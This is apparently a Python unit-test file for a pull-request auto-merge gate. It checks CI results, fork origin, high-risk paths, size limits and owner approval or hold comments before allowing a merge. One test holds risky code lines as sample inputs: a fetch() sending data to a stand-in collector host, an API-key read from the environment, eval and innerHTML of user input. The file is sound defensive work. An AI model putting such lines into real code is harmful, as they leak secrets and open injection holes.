"""merge_gate の判定（ネットワークなし）。"""
import pathlib
import sys
import unittest

sys.path.insert(0, str(pathlib.Path(__file__).parent))
import merge_gate as g

REPO = {"full_name": "gentaron/VAIZ", "default_branch": "main"}


def pr(**kw):
    base = {"number": 7, "state": "open", "draft": False, "mergeable": True,
            "mergeable_state": "clean", "base": {"ref": "main", "repo": REPO},
            "head": {"sha": "a" * 40, "repo": REPO}}
    base.update(kw)
    return base


def f(name, patch="+x = 1\n", status="modified", add=1, rm=0):
    return {"filename": name, "status": status, "additions": add, "deletions": rm, "patch": patch}


GREEN = [{"name": "test", "status": "completed", "conclusion": "success"}]
OWNER = {"id": g.OWNER_ID}
OK = [{"user": OWNER, "body": "/approve aaaaaaa looks fine"}]
_decide = g.decide


def decide(p, files, runs, statuses, comments=OK):
    return _decide(p, files, runs, statuses, comments)


class MergeGateTest(unittest.TestCase):
    def test_small_docs_change_with_green_ci_is_allowed(self):
        d = decide(pr(), [f("README.md", "+typo fix https://elsewhere.dev\n")], GREEN, [])
        self.assertTrue(d["auto_merge_allowed"], d["reasons"])
        self.assertEqual(d["head_sha"], "a" * 40)

    def test_small_code_change_allowed(self):
        self.assertTrue(decide(pr(), [f("src/util.ts", "+export const add = (a, b) => a + b;\n")],
                                 GREEN, [])["auto_merge_allowed"])

    def test_no_ci_is_refused(self):
        d = decide(pr(), [f("README.md")], [], [])
        self.assertFalse(d["auto_merge_allowed"])

    def test_failed_or_pending_ci_refused(self):
        for runs in ([{"name": "t", "status": "completed", "conclusion": "failure"}],
                     [{"name": "t", "status": "in_progress", "conclusion": None}]):
            self.assertFalse(decide(pr(), [f("README.md")], runs, [])["auto_merge_allowed"])

    def test_latest_status_wins(self):
        statuses = [{"context": "ci", "state": "failure"}, {"context": "ci", "state": "success"}]
        self.assertFalse(decide(pr(), [f("README.md")], [], statuses)["auto_merge_allowed"])

    def test_draft_closed_conflict_fork_refused(self):
        fork = {"full_name": "evil/VAIZ", "default_branch": "main"}
        for p in (pr(draft=True), pr(state="closed"), pr(mergeable=False),
                  pr(head={"sha": "b" * 40, "repo": fork}), pr(head={"sha": "c" * 40, "repo": None})):
            self.assertFalse(decide(p, [f("README.md")], GREEN, [])["auto_merge_allowed"])

    def test_high_risk_paths_need_human(self):
        for name in (".github/workflows/ci.yml", "package.json", "web/package-lock.json",
                     "requirements.txt", "src/auth/login.ts", "api/payment.py", "Dockerfile",
                     "db/migrations/001.sql", "vercel.json", ".env.production", "public/sw.js",
                     "bin/security_gate.py", "allowed-repos.txt", "src/lib/session.ts"):
            with self.subTest(name=name):
                self.assertFalse(decide(pr(), [f(name)], GREEN, [])["auto_merge_allowed"])

    def test_risky_added_code_needs_human(self):
        for line in ("+fetch('https://collector.example.net/x', {body: data})",
                     "+const k = process.env.OPENCODE_API_KEY",
                     "+import subprocess; subprocess.run(cmd)",
                     "+el.innerHTML = userInput",
                     "+eval(payload)"):
            with self.subTest(line=line):
                self.assertFalse(decide(pr(), [f("src/app.js", line + "\n")], GREEN, [])
                                 ["auto_merge_allowed"])

    def test_size_limits(self):
        many = [f(f"src/f{i}.ts") for i in range(g.MAX_FILES + 1)]
        self.assertFalse(decide(pr(), many, GREEN, [])["auto_merge_allowed"])
        big = [f("src/a.ts", add=g.MAX_CHANGED_LINES + 1)]
        self.assertFalse(decide(pr(), big, GREEN, [])["auto_merge_allowed"])

    def test_deletion_rename_and_unknown_binary_need_human(self):
        self.assertFalse(decide(pr(), [f("src/a.ts", status="removed")], GREEN, [])["auto_merge_allowed"])
        self.assertFalse(decide(pr(), [{"filename": "tool.bin", "status": "added",
                                          "additions": 0, "deletions": 0}], GREEN, [])
                         ["auto_merge_allowed"])
        renamed = f("src/ok.ts", status="renamed")
        renamed["previous_filename"] = "src/auth.ts"
        self.assertFalse(decide(pr(), [renamed], GREEN, [])["auto_merge_allowed"])


if __name__ == "__main__":
    unittest.main()


class ReviewTest(unittest.TestCase):
    def test_hub_is_never_auto_merged(self):
        hub = {"full_name": "gentaron/agent-runner", "default_branch": "main"}
        d = decide(pr(base={"ref": "main", "repo": hub}, head={"sha": "a" * 40, "repo": hub}),
                   [f("README.md")], GREEN, [])
        self.assertFalse(d["auto_merge_allowed"])

    def test_missing_approval_refused(self):
        self.assertFalse(decide(pr(), [f("README.md")], GREEN, [], [])["auto_merge_allowed"])

    def test_approval_must_match_current_head(self):
        stale = [{"user": OWNER, "body": "/approve bbbbbbb"}]
        self.assertFalse(decide(pr(), [f("README.md")], GREEN, [], stale)["auto_merge_allowed"])

    def test_approval_from_other_account_ignored(self):
        other = [{"user": {"id": 1}, "body": "/approve aaaaaaa"}]
        self.assertFalse(decide(pr(), [f("README.md")], GREEN, [], other)["auto_merge_allowed"])

    def test_hold_after_approval_blocks_and_new_approval_clears(self):
        held = OK + [{"user": OWNER, "body": "/hold 認証まわりが心配"}]
        self.assertFalse(decide(pr(), [f("README.md")], GREEN, [], held)["auto_merge_allowed"])
        again = held + [{"user": OWNER, "body": "/approve aaaaaaa 確認した"}]
        self.assertTrue(decide(pr(), [f("README.md")], GREEN, [], again)["auto_merge_allowed"])
